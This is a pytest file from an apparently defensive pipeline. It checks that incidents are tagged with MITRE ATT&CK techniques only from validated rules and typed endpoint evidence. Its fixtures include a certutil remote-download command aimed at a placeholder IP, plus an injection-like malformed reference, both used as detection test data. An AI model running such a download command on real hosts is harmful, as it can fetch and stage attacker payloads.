# SPDX-FileCopyrightText: 2026 Ivan Rozenblad
# SPDX-License-Identifier: Apache-2.0

"""Incident ATT&CK coverage names a technique only on reviewed evidence.

A technique on an incident is a claim an analyst acts on, so the ways it could
be wrong are held closed here rather than described:

* **A dead reference stops the stamp.** A technique that is unknown, revoked or
  deprecated in the pinned release, or a catalog that names a different release
  than the corpus, raises — for the whole catalog and before any rule matches.
* **Text cannot become a technique.** The strings a behavioral rule matches on
  are worthless anywhere but the typed fields of an eligible endpoint record.
  The same command line in a message, in a verbatim-retained record, or in
  another telemetry domain stamps nothing.
* **Partial coverage is refused, not reported.** An incident naming an event
  outside the window raises instead of counting what it could find.
* **There is one mapping path.** ``pipeline/coverage.py`` imports neither the
  event→technique ruleset nor any agent at runtime, and ``correlation/`` still
  holds no ATT&CK reference at all.
"""

from __future__ import annotations

import ast
from dataclasses import replace
from pathlib import Path
from typing import Any

import pytest

from agents.tools.behavior_runtime import BehavioralRules, load_behavioral_rules
from attack import Corpus, load_corpus
from correlation import assemble
from ingest import normalize
from pipeline import CoverageError, PipelineError, run_cycle, stamp
from pipeline.coverage import validated_names
from store import EventStore, Query

_REPO_ROOT = Path(__file__).resolve().parents[2]
_COVERAGE = _REPO_ROOT / "pipeline" / "coverage.py"

#: The command line ``certutil_remote_download`` matches on a Sysmon process event.
_COMMAND = "certutil -urlcache http://198.51.100.20/a"


def _sysmon(image: str, command: str) -> dict[str, Any]:
    return {
        "Provider": "Microsoft-Windows-Sysmon",
        "EventID": 1,
        "Computer": "ws-01.lab.example",
        "EventData": {
            "Image": image,
            "CommandLine": command,
            "ParentImage": "explorer.exe",
            "User": "LAB\\alice",
        },
    }


@pytest.fixture(scope="module")
def rules() -> BehavioralRules:
    return load_behavioral_rules()


@pytest.fixture(scope="module")
def corpus() -> Corpus:
    return load_corpus()


def _with_technique(rules: BehavioralRules, technique_id: str) -> BehavioralRules:
    """The shipped catalog with one rule's reference replaced."""
    first, *rest = rules.rules
    return replace(rules, rules=(replace(first, techniques=(technique_id,)), *rest))


def _window(root: Path, *records: str | dict[str, Any]) -> tuple[Any, ...]:
    with EventStore.open(root) as store:
        store.append_many(tuple(normalize(record) for record in records), ingested_at=100.0)
        return store.query(Query(newest_first=False, limit=1000))


@pytest.mark.security
def test_the_shipped_catalog_resolves_active_in_the_pinned_corpus(
    rules: BehavioralRules, corpus: Corpus
) -> None:
    names = validated_names(rules, corpus)
    assert set(names) == {technique for rule in rules.rules for technique in rule.techniques}
    assert all(names.values())


@pytest.mark.security
@pytest.mark.parametrize(
    "technique_id",
    ["T9999", "T9999.999", "not-a-technique", "", "T1059; DROP", "t1059"],
)
def test_an_unknown_or_malformed_reference_refuses_the_whole_catalog(
    rules: BehavioralRules, corpus: Corpus, technique_id: str
) -> None:
    with pytest.raises(CoverageError):
        validated_names(_with_technique(rules, technique_id), corpus)


@pytest.mark.security
@pytest.mark.parametrize("bad", [["T1059"], {"id": "T1059"}, 1059, None])
def test_a_non_string_reference_is_refused_as_a_coverage_error(
    rules: BehavioralRules, corpus: Corpus, bad: Any
) -> None:
    """One error type for every anomaly: an unhashable id must not escape as TypeError."""
    with pytest.raises(CoverageError):
        validated_names(_with_technique(rules, bad), corpus)


@pytest.mark.security
def test_a_revoked_or_deprecated_reference_is_refused_and_names_its_status(
    rules: BehavioralRules, corpus: Corpus
) -> None:
    assert corpus.tombstones, "the pinned corpus should carry tombstones to test against"
    for technique_id, tombstone in list(corpus.tombstones.items())[:5]:
        with pytest.raises(CoverageError, match=tombstone.status):
            validated_names(_with_technique(rules, technique_id), corpus)


@pytest.mark.security
def test_a_catalog_naming_another_attack_release_is_refused(
    rules: BehavioralRules, corpus: Corpus
) -> None:
    with pytest.raises(CoverageError, match="refusing to stamp"):
        validated_names(replace(rules, attack_version=corpus.attack_version + ".stale"), corpus)


@pytest.mark.security
def test_a_dead_reference_fails_the_cycle_even_when_its_rule_never_matches(
    tmp_path: Path, rules: BehavioralRules, corpus: Corpus
) -> None:
    """The refusal must not depend on which rule happens to fire."""
    with EventStore.open(tmp_path) as store:
        store.append_many(
            (
                normalize(_sysmon("notepad.exe", "notepad.exe a.txt")),
                normalize(_sysmon("calc.exe", "calc.exe")),
            ),
            ingested_at=100.0,
        )
        with pytest.raises(CoverageError):
            run_cycle(store, behavioral_rules=_with_technique(rules, "T9999"), corpus=corpus)


@pytest.mark.security
def test_a_coverage_error_is_handled_on_the_cli_paths_that_hold_the_cursor() -> None:
    """``run_pipeline`` catches ``ValueError``; the dashboard catches it too."""
    assert issubclass(CoverageError, ValueError)
    assert issubclass(CoverageError, PipelineError)


@pytest.mark.security
@pytest.mark.parametrize(
    "record",
    [
        # Prose carrying the rule's own strings: retained verbatim, never typed.
        f"Process Create: Image: certutil.exe CommandLine: {_COMMAND}",
        # Truncated JSON — the verbatim residual AGENTS.md §5 stage 6 names.
        '{"Provider":"Microsoft-Windows-Sysmon","EventID":1,"EventData":{"Image":"certutil.exe",'
        f'"CommandLine":"{_COMMAND}",',
        # A different Sysmon event id carrying the same fields.
        {**_sysmon("certutil.exe", _COMMAND), "EventID": 11},
        # Another telemetry domain with the command in a modelled field.
        {
            "userPrincipalName": "alice@corp.example",
            "ipAddress": "198.51.100.7",
            "createdDateTime": "2026-10-14T01:05:00Z",
            "id": "e2",
            "appDisplayName": _COMMAND,
            "status": {"errorCode": 0},
            "userDisplayName": "certutil.exe",
        },
    ],
)
def test_rule_strings_outside_typed_endpoint_fields_stamp_nothing(
    tmp_path: Path, rules: BehavioralRules, corpus: Corpus, record: str | dict[str, Any]
) -> None:
    window = _window(tmp_path, record, record if isinstance(record, str) else {**record, "x": 1})
    # Coverage of the events themselves, whether or not they correlate.
    event = window[0].event
    assert rules.evaluate_event(event)[1] == ()
    for coverage in stamp(assemble(window), window, rules, corpus):
        assert coverage.techniques == ()
        assert coverage.events_matched == 0


@pytest.mark.security
def test_the_same_strings_in_typed_fields_do_stamp(
    tmp_path: Path, rules: BehavioralRules, corpus: Corpus
) -> None:
    """Positive control: without it the test above could pass on a dead rule."""
    window = _window(
        tmp_path, _sysmon("certutil.exe", _COMMAND), _sysmon("notepad.exe", "notepad.exe")
    )
    incidents = assemble(window)
    assert len(incidents) == 1
    assert stamp(incidents, window, rules, corpus)[0].techniques


@pytest.mark.security
def test_an_incident_naming_an_event_outside_the_window_is_refused(
    tmp_path: Path, rules: BehavioralRules, corpus: Corpus
) -> None:
    window = _window(
        tmp_path, _sysmon("certutil.exe", _COMMAND), _sysmon("notepad.exe", "notepad.exe")
    )
    incidents = assemble(window)
    assert incidents
    with pytest.raises(CoverageError, match="partial coverage"):
        stamp(incidents, window[:1], rules, corpus)


@pytest.mark.security
def test_no_event_text_reaches_a_stamped_string(
    tmp_path: Path, rules: BehavioralRules, corpus: Corpus
) -> None:
    """Every string on a coverage record is corpus-, rule- or store-declared."""
    marker = "ZZ-attacker-chosen-ZZ"
    window = _window(
        tmp_path,
        _sysmon("certutil.exe", f"{_COMMAND}?{marker}"),
        _sysmon("certutil.exe", f"{_COMMAND}#{marker}"),
    )
    coverage = stamp(assemble(window), window, rules, corpus)
    assert coverage and coverage[0].techniques
    assert marker not in repr(coverage)
    rule_names = {rule.name for rule in rules.rules}
    ids = {item.event_id for item in window}
    for item in coverage[0].techniques:
        assert set(item.rules) <= rule_names
        assert set(item.event_ids) <= ids
        assert item.name == corpus.techniques[item.technique_id].name


def _runtime_imports(path: Path) -> set[str]:
    """Top-level modules imported outside ``if TYPE_CHECKING:``."""
    tree = ast.parse(path.read_text(encoding="utf-8"))
    guarded: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.If) and "TYPE_CHECKING" in ast.dump(node.test):
            guarded.update(id(child) for child in ast.walk(node))
    found: set[str] = set()
    for node in ast.walk(tree):
        if id(node) in guarded:
            continue
        if isinstance(node, ast.Import):
            found.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module:
            found.add(node.module)
    return found


@pytest.mark.security
def test_coverage_is_not_a_second_mapping_path() -> None:
    imports = _runtime_imports(_COVERAGE)
    assert not {name for name in imports if name.split(".")[0] == "agents"}, imports
    assert not {name for name in imports if "mapping" in name}, imports
    # The helper sees a planted import, so the assertion above is not vacuous.
    planted = _COVERAGE.parent / "_planted_for_test.py"
    try:
        planted.write_text("from agents.mapping import MappingEngine\n", encoding="utf-8")
        assert "agents.mapping" in _runtime_imports(planted)
    finally:
        planted.unlink()


@pytest.mark.security
def test_the_pipeline_package_never_imports_attack_at_runtime() -> None:
    """``compliance`` → ``sli`` → ``pipeline`` must not bind ``attack`` on import.

    The corpus-integrity control has to be importable before ``attack`` is
    resolved, or a package planted on ``sys.path`` runs at import time. The
    first version of ``pipeline/coverage.py`` imported it at module level and
    turned the shadow-package test red; this holds the fix.
    """
    for path in sorted((_REPO_ROOT / "pipeline").rglob("*.py")):
        imports = _runtime_imports(path)
        assert not {name for name in imports if name.split(".")[0] == "attack"}, (
            f"{path.name}: {imports}"
        )


@pytest.mark.security
def test_correlation_still_holds_no_attack_reference() -> None:
    """Stamping lives in ``pipeline/``; the correlator stays a pure grouper."""
    for path in sorted((_REPO_ROOT / "correlation").glob("*.py")):
        imports = _runtime_imports(path)
        assert not {n for n in imports if n.split(".")[0] in {"attack", "agents", "pipeline"}}, (
            f"{path.name}: {imports}"
        )
